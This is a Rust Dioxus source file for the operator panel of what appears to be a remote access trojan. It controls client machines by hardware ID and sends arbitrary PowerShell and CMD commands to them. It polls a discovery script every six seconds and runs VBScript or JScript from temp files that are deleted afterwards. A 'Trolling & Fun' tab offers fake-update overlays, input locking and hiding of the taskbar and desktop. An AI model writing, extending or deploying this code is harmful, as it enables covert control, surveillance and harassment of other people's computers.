use dioxus::prelude::*;
use lucide_dioxus::{
    TriangleAlert, Code, HardDrive, Settings2, Volume2
};
use shared::models::shell::{ShellRequest, ShellType};
use crate::auth_state::AuthState;

pub mod system;
pub mod trolling;
pub mod media;
pub mod scripting;
pub mod discovery;

use system::SystemTab;
use trolling::TrollingTab;
use media::MediaTab;
use scripting::ScriptingTab;
use discovery::DISCOVERY_SCRIPT;

async fn sleep_one_second() {
    crate::sleep(std::time::Duration::from_secs(1)).await;
}

#[component]
pub fn Options(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let mut active_tab = use_signal(|| "system".to_string());

    // 1. System Actions State
    let system_status = use_signal(|| "Normal Operation".to_string());
    let mut updates_enabled = use_signal(|| true);
    let mut caps_lock_on = use_signal(|| false);
    let cd_tray_open = use_signal(|| false);

    // 2. Trolling & Unified Overlay State
    let overlay_type = use_signal(|| "black".to_string()); // "black" or "updates"
    let overlay_duration = use_signal(|| 0); // 0 = Indefinite, 10, 30, 60, 300, 600, 1800
    let mut overlay_active = use_signal(|| false);
    let mut overlay_time_left = use_signal(|| 0);
    
    let screen_rotation = use_signal(|| 0); // 0, 90, 180, 270
    let selected_loop = use_signal(|| "beep".to_string());
    let loop_active = use_signal(|| false);
    let taskbar_hidden = use_signal(|| false);
    let desktop_hidden = use_signal(|| false);
    let input_locked = use_signal(|| false);

    // 3. Audio & Media State
    let mut volume_pct = use_signal(|| None::<i32>);
    let mut is_muted = use_signal(|| None::<bool>);
    let mut mic_volume_pct = use_signal(|| None::<i32>);
    let mut mic_is_muted = use_signal(|| None::<bool>);
    let audio_url = use_signal(|| "https://www.learningcontainer.com/wp-content/uploads/2020/02/Kalimba-online-audio-converter.com_-1.wav".to_string());
    let audio_repeat = use_signal(|| false);
    let mut audio_playing = use_signal(|| false);
    let mut audio_status = use_signal(|| "Stopped".to_string());
    let background_url = use_signal(|| "https://images.unsplash.com/photo-1618005182384-a83a8bd57fbe".to_string());
    let mut background_status = use_signal(|| "Default Windows Background".to_string());
    
    let last_vol_interaction = use_signal(|| 0u64);
    let last_mic_interaction = use_signal(|| 0u64);

    // 4. Advanced Controls State
    let script_lang = use_signal(|| "powershell".to_string());
    let script_code = use_signal(|| "# Input script here\nGet-Process | Select-Object -First 10".to_string());
    let mut terminal_output = use_signal(Vec::<String>::new);
    let mut last_result_id = use_signal(|| 0i64);
    let mut notify_enabled = use_signal(|| true);

    // Overlay Countdown Ticker
    let _timer_loop = use_future(move || async move {
        loop {
            sleep_one_second().await;
            if overlay_active() {
                let left = overlay_time_left();
                if left > 1 {
                    overlay_time_left.set(left - 1);
                } else if left == 1 {
                    overlay_time_left.set(0);
                    if overlay_duration() > 0 {
                        overlay_active.set(false);
                    }
                }
            }
        }
    });

    // Helper: Dispatch PowerShell or CMD Shell command asynchronously
    let dispatch_shell_cmd = {
        let hwid = hwid.clone();
        move |shell_type: ShellType, command: String| {
            let hwid = hwid.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let req = ShellRequest {
                        shell: shell_type,
                        command,
                    };
                    let _ = c.post(format!("{}/api/clients/{}/execute", api_url, hwid))
                        .json(&req)
                        .send()
                        .await;
                }
            });
        }
    };

    // Helper: Send Delete Client connection
    let delete_client_connection = {
        let hwid = hwid.clone();
        move || {
            let hwid = hwid.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let _ = c.delete(format!("{}/api/clients/{}", api_url, hwid))
                        .send()
                        .await;
                }
            });
        }
    };

    // Advanced Console Poller: checks for new results and appends them
    let poll_hwid = hwid.clone();
    let auth_poll = auth;
    let _poll_results = use_future(move || {
        let poll_hwid = poll_hwid.clone();
        let auth = auth_poll;
        async move {
            loop {
                crate::sleep(std::time::Duration::from_secs(2)).await;
                if poll_hwid.is_empty() {
                    continue;
                }
                let url = format!(
                    "{}/api/clients/{}/results?plugin_id=2&since_id={}",
                    AuthState::api_url(),
                    poll_hwid,
                    *last_result_id.peek()
                );
                if let Some(client) = auth.api_client() {
                    if let Ok(resp) = client.get(&url).send().await {
                        if let Ok(results) = resp.json::<Vec<shared::models::task::TaskResult>>().await {
                            for result in results {
                                if result.id > *last_result_id.peek() {
                                    last_result_id.set(result.id);
                                }
                                if let Some(data) = &result.data {
                                    if let Ok(shell_resp) = serde_json::from_value::<shared::models::shell::ShellResponse>(data.clone()) {
                                        let mut out = terminal_output.peek().clone();
                                        let mut new_wallpaper = None;
                                        let mut processed_discovery = false;
                                        if !shell_resp.stdout.is_empty() {
                                            for line in shell_resp.stdout.lines() {
                                                // Handle system discovery result parsing
                                                if line.starts_with("CUMSTER_DISCOVERY_RESULT:") {
                                                     if let Some(json_str) = line.strip_prefix("CUMSTER_DISCOVERY_RESULT:") {
                                                          #[derive(serde::Deserialize)]
                                                          struct DiscoveryResult {
                                                              updates: bool,
                                                              capslock: bool,
                                                              volume: Option<i32>,
                                                              mute: Option<bool>,
                                                              mic_volume: Option<i32>,
                                                              mic_mute: Option<bool>,
                                                              wallpaper: String,
                                                              balloontips: bool,
                                                          }
                                                          if let Ok(disc) = serde_json::from_str::<DiscoveryResult>(json_str) {
                                                              updates_enabled.set(disc.updates);
                                                              caps_lock_on.set(disc.capslock);
                                                              let now = chrono::Utc::now().timestamp_millis() as u64;
                                                              if let Some(v) = disc.volume {
                                                                  if now.saturating_sub(*last_vol_interaction.peek()) > 8000 {
                                                                      volume_pct.set(Some(v));
                                                                  }
                                                              }
                                                              if let Some(m) = disc.mute {
                                                                  if now.saturating_sub(*last_vol_interaction.peek()) > 8000 {
                                                                      is_muted.set(Some(m));
                                                                  }
                                                              }
                                                              if let Some(mv) = disc.mic_volume {
                                                                  if now.saturating_sub(*last_mic_interaction.peek()) > 8000 {
                                                                      mic_volume_pct.set(Some(mv));
                                                                  }
                                                              }
                                                              if let Some(mm) = disc.mic_mute {
                                                                  if now.saturating_sub(*last_mic_interaction.peek()) > 8000 {
                                                                      mic_is_muted.set(Some(mm));
                                                                  }
                                                              }
                                                              if disc.wallpaper.is_empty() {
                                                                  background_status.set("Default Background".to_string());
                                                              } else {
                                                                  background_status.set(disc.wallpaper);
                                                              }
                                                              notify_enabled.set(disc.balloontips);
                                                          }
                                                      }
                                                      processed_discovery = true;
                                                    continue;
                                                }
                                                if line.starts_with("CUMSTER_AUDIO_STATUS:") {
                                                     if let Some(status) = line.strip_prefix("CUMSTER_AUDIO_STATUS:") {
                                                          match status {
                                                              "Downloading" => {
                                                                   audio_status.set("Downloading...".to_string());
                                                              },
                                                              "Playing" => {
                                                                   audio_status.set("Playing".to_string());
                                                                   audio_playing.set(true);
                                                              },
                                                              "Stopped" => {
                                                                   audio_status.set("Stopped".to_string());
                                                                   audio_playing.set(false);
                                                              },
                                                              "Error" => {
                                                                   audio_status.set("Failed to Play".to_string());
                                                                   audio_playing.set(false);
                                                              },
                                                              _ => {}
                                                          }
                                                     }
                                                     continue;
                                                }
                                                
                                                out.push(line.to_string());
                                                // Check for wallpaper path output
                                                if line.contains(":\\") && (line.ends_with(".jpg") || line.ends_with(".png") || line.ends_with(".bmp") || line.ends_with(".jpeg")) {
                                                    new_wallpaper = Some(line.to_string());
                                                }
                                            }
                                        }
                                        if processed_discovery {
                                            continue;
                                        }
                                        if let Some(wp) = new_wallpaper {
                                            background_status.set(wp);
                                        }
                                        if !shell_resp.stderr.is_empty() {
                                            for line in shell_resp.stderr.lines() {
                                                out.push(format!("[ERROR] {}", line));
                                            }
                                        }
                                        if let Some(code) = shell_resp.exit_code {
                                            out.push(format!("[+] Process exited with status code: {}", code));
                                        }
                                        terminal_output.set(out);
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    });

    // Run active system configuration discovery on component mount and periodically every 6 seconds
    let mount_hwid = hwid.clone();
    let dispatch_mount = dispatch_shell_cmd.clone();
    let _mount_discovery = use_future(move || {
        let dispatch = dispatch_mount.clone();
        let hwid = mount_hwid.clone();
        async move {
            if hwid.is_empty() {
                return;
            }
            crate::sleep(std::time::Duration::from_millis(500)).await;
            dispatch(ShellType::Powershell, DISCOVERY_SCRIPT.to_string());
            loop {
                crate::sleep(std::time::Duration::from_secs(6)).await;
                dispatch(ShellType::Powershell, DISCOVERY_SCRIPT.to_string());
            }
        }
    });

    let mut toggle_overlay = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move |_| {
            if overlay_active() {
                overlay_active.set(false);
                overlay_time_left.set(0);
                
                let hwid = hwid.clone();
                let auth = auth.clone();
                spawn(async move {
                    let api_url = AuthState::api_url();
                    if let Some(c) = auth.api_client() {
                        let req = shared::models::trolling::OverlayRequest {
                            active: false,
                            overlay_type: "black".to_string(),
                            duration: 0,
                        };
                        let _ = c.post(format!("{}/api/clients/{}/trolling/overlay", api_url, hwid))
                            .json(&req)
                            .send()
                            .await;
                    }
                });
            } else {
                let duration = overlay_duration();
                let o_type = overlay_type();
                overlay_active.set(true);
                overlay_time_left.set(duration);
                
                let hwid = hwid.clone();
                let auth = auth.clone();
                spawn(async move {
                    let api_url = AuthState::api_url();
                    if let Some(c) = auth.api_client() {
                        let req = shared::models::trolling::OverlayRequest {
                            active: true,
                            overlay_type: o_type,
                            duration,
                        };
                        let _ = c.post(format!("{}/api/clients/{}/trolling/overlay", api_url, hwid))
                            .json(&req)
                            .send()
                            .await;
                    }
                });
            }
        }
    };

    let mut execute_script = {
        let dispatch = dispatch_shell_cmd.clone();
        let hwid = hwid.clone();
        move |_| {
            let mut output = terminal_output();
            output.push(format!("[~] Executing {} script on client...", script_lang()));
            output.push("[*] Sent payload to client queue.".to_string());
            output.push("[+] Client received payload. Output pending...".to_string());
            terminal_output.set(output);

            let hwid = hwid.clone();
            let lang = script_lang();
            let code = script_code();
            let dispatch = dispatch.clone();

            spawn(async move {
                // Seed last_result_id with current max to only print subsequent outputs
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let results_url = format!("{}/api/clients/{}/results?plugin_id=2&desc=true", api_url, hwid);
                    if let Ok(resp) = c.get(&results_url).send().await {
                        if let Ok(results) = resp.json::<Vec<shared::models::task::TaskResult>>().await {
                            if let Some(first) = results.first() {
                                last_result_id.set(first.id);
                            }
                        }
                    }
                }

                let (shell, command) = match lang.as_str() {
                    "cmd" => (ShellType::Cmd, code),
                    "powershell" => (ShellType::Powershell, code),
                    "vbscript" => {
                        let script_vbs = format!(
                            "$code = @'\n{}\n'@\n$temp = Join-Path $env:TEMP ([Guid]::NewGuid().ToString() + '.vbs')\n[System.IO.File]::WriteAllText($temp, $code)\nStart-Process wscript.exe -ArgumentList $temp -Wait\nRemove-Item $temp -Force -ErrorAction SilentlyContinue",
                            code
                        );
                        (ShellType::Powershell, script_vbs)
                    },
                    "javascript" => {
                        let script_js = format!(
                            "$code = @'\n{}\n'@\n$temp = Join-Path $env:TEMP ([Guid]::NewGuid().ToString() + '.js')\n[System.IO.File]::WriteAllText($temp, $code)\nStart-Process cscript.exe -ArgumentList $temp -Wait\nRemove-Item $temp -Force -ErrorAction SilentlyContinue",
                            code
                        );
                        (ShellType::Powershell, script_js)
                    },
                    _ => (ShellType::Powershell, code),
                };

                dispatch(shell, command);
            });
        }
    };

    let mut clear_terminal = move |_| {
        terminal_output.set(Vec::new());
    };

    rsx! {
        div { 
            style: "display: flex; height: 100%; width: 100%; background: transparent; color: var(--text); font-family: 'Inter', sans-serif; overflow: hidden; box-sizing: border-box;",
            
            // Left Sidebar Navigation
            div { 
                style: "width: 200px; border-right: 1px solid var(--border); background: rgba(0,0,0,0.25); backdrop-filter: blur(20px); padding: 1.25rem; display: flex; flex-direction: column; justify-content: space-between; box-sizing: border-box;",
                
                // Top Tab list
                div { style: "display: flex; flex-direction: column; gap: 6px;",
                    div { style: "margin-bottom: 1.5rem; display: flex; align-items: center; gap: 8px;",
                        span { style: "color: #d97706;", Settings2 { size: 18 } }
                        h2 { style: "margin: 0; font-size: 0.95rem; font-weight: 700; background: linear-gradient(135deg, #f8fafc, #d97706); -webkit-background-clip: text; -webkit-text-fill-color: transparent;",
                            "Client Controls"
                        }
                    }
                    
                    button {
                        style: format!("display: flex; align-items: center; gap: 8px; padding: 0.6rem 0.75rem; border-radius: 6px; border: none; font-size: 0.8rem; font-weight: 500; text-align: left; cursor: pointer; transition: all 0.15s; {}",
                            if active_tab() == "system" { "background: #d97706; color: white; box-shadow: 0 4px 10px rgba(2, 132, 199, 0.25);" } else { "background: transparent; color: #94a3b8; hover:background: rgba(255,255,255,0.02); hover:color: #f8fafc;" }
                        ),
                        onclick: move |_| active_tab.set("system".to_string()),
                        HardDrive { size: 14 }
                        "System Actions"
                    }
                    
                    button {
                        style: format!("display: flex; align-items: center; gap: 8px; padding: 0.6rem 0.75rem; border-radius: 6px; border: none; font-size: 0.8rem; font-weight: 500; text-align: left; cursor: pointer; transition: all 0.15s; {}",
                            if active_tab() == "trolling" { "background: #d97706; color: white; box-shadow: 0 4px 10px rgba(2, 132, 199, 0.25);" } else { "background: transparent; color: #94a3b8; hover:background: rgba(255,255,255,0.02); hover:color: #f8fafc;" }
                        ),
                        onclick: move |_| active_tab.set("trolling".to_string()),
                        TriangleAlert { size: 14 }
                        "Trolling & Fun"
                    }
                    
                    button {
                        style: format!("display: flex; align-items: center; gap: 8px; padding: 0.6rem 0.75rem; border-radius: 6px; border: none; font-size: 0.8rem; font-weight: 500; text-align: left; cursor: pointer; transition: all 0.15s; {}",
                            if active_tab() == "media" { "background: #d97706; color: white; box-shadow: 0 4px 10px rgba(2, 132, 199, 0.25);" } else { "background: transparent; color: #94a3b8; hover:background: rgba(255,255,255,0.02); hover:color: #f8fafc;" }
                        ),
                        onclick: move |_| active_tab.set("media".to_string()),
                        Volume2 { size: 14 }
                        "Audio & Media"
                    }
                    
                    button {
                        style: format!("display: flex; align-items: center; gap: 8px; padding: 0.6rem 0.75rem; border-radius: 6px; border: none; font-size: 0.8rem; font-weight: 500; text-align: left; cursor: pointer; transition: all 0.15s; {}",
                            if active_tab() == "scripting" { "background: #d97706; color: white; box-shadow: 0 4px 10px rgba(2, 132, 199, 0.25);" } else { "background: transparent; color: #94a3b8; hover:background: rgba(255,255,255,0.02); hover:color: #f8fafc;" }
                        ),
                        onclick: move |_| active_tab.set("scripting".to_string()),
                        Code { size: 14 }
                        "Advanced Tools"
                    }
                }
                
                // Footer details
                div { style: "display: flex; flex-direction: column; gap: 4px; border-top: 1px solid rgba(255, 255, 255, 0.05); padding-top: 1rem;",
                    span { style: "font-size: 0.6rem; color: #475569; text-transform: uppercase; font-weight: 600; letter-spacing: 0.5px;", "Active HWID" }
                    span { style: "font-family: monospace; font-size: 0.68rem; color: #64748b; word-break: break-all;", "{hwid}" }
                }
            }
            
            // Main Panel content
            div { 
                style: "flex: 1; padding: 1.25rem; display: flex; flex-direction: column; overflow-y: auto; background: rgba(0,0,0,0.15); backdrop-filter: blur(10px); box-sizing: border-box;",
                
                match active_tab().as_str() {
                    "system" => rsx! {
                        SystemTab {
                            hwid: hwid.clone(),
                            system_status,
                            updates_enabled,
                            caps_lock_on,
                            cd_tray_open,
                            on_delete_connection: move |_| delete_client_connection(),
                            on_dispatch_cmd: move |(shell, cmd)| dispatch_shell_cmd(shell, cmd),
                        }
                    },
                    "trolling" => rsx! {
                        TrollingTab {
                            hwid: hwid.clone(),
                            overlay_active,
                            overlay_type,
                            overlay_duration,
                            overlay_time_left,
                            screen_rotation,
                            selected_loop,
                            loop_active,
                            taskbar_hidden,
                            desktop_hidden,
                            input_locked,
                            on_toggle_overlay: move |_| toggle_overlay(()),
                        }
                    },
                    "media" => rsx! {
                        MediaTab {
                            hwid: hwid.clone(),
                            volume_pct,
                            is_muted,
                            mic_volume_pct,
                            mic_is_muted,
                            audio_url,
                            audio_repeat,
                            audio_playing,
                            audio_status,
                            background_url,
                            background_status,
                            last_vol_interaction,
                            last_mic_interaction,
                            on_dispatch_cmd: move |(shell, cmd)| dispatch_shell_cmd(shell, cmd),
                        }
                    },
                    "scripting" => rsx! {
                        ScriptingTab {
                            hwid: hwid.clone(),
                            script_lang,
                            script_code,
                            terminal_output,
                            notify_enabled,
                            on_execute_script: move |_| execute_script(()),
                            on_clear_terminal: move |_| clear_terminal(()),
                            on_dispatch_cmd: move |(shell, cmd)| dispatch_shell_cmd(shell, cmd),
                        }
                    },
                    _ => rsx! { "No view" },
                }
            }
        }
    }
}
